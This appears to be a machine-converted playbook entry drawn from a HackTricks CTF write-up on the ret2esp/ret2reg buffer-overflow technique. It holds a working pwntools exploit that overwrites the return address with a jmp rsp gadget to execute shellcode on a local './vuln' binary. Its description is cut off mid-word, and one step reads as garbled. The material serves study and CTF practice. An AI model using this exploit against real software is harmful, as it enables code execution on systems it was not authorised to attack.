---
id: challenge-ret2esp-ret2reg-b5b472
name: Ret2esp / Ret2reg
description: Because the ESP (Stack Pointer) always points to the top of the stack, this technique involves replacing the EIP (Instruction Pointer) with the address of a jmp esp or call esp instruction. By doing this, the shellcode is placed right after the overwritten EIP. When the ret instruction executes, ESP points to the next address, precisely where the shellcode is stored. If Address Space Layout Randomization (ASLR) is not enabled in Windows or Linux, it's possible to use jmp esp or call esp instructions found in shared libraries. However, with ASLR active, one might need to look within the vulnera
category: pwn
triggers: [ret2esp ret2reg, buffer_overflow, unknown, ret2esp, ret2reg]
tools: [python, pwntools]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: shishirsub10-hacktricks-178f0ddeba3c
source_type: challenge
version: 1.0.0
level: advanced
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Ret2esp / Ret2reg

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-178f0ddeba3c.json` (`TECH-4B585396E5356D77`)
**Source validation:** `imported`

## When to use

- Ret2esp / Ret2reg
- buffer_overflow
- Unknown

## Steps

### 1. Lacking space

If you are lacking space to write after overwriting RIP (maybe just a few bytes), write an initial jmp shellcode like: And write the shellcode early in the stack. Documented artifact: sub rsp, 0x30 jmp rsp

### 2. Example

You can find an example of this technique in https://ir0nstone.gitbook.io/notes/types/stack/reliable-shellcode/using-rsp with a final exploit like:

```python
from pwn import *

elf = context.binary = ELF('./vuln')
p = process()

jmp_rsp = next(elf.search(asm('jmp rsp')))

payload = b'A' * 120
payload += p64(jmp_rsp)
payload += asm('''
    sub rsp, 10;
    jmp rsp;
''')

pause()
p.sendlineafter('RSP!\n', payload)
p.interactive()
```

## Placeholders to review

`RSP`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
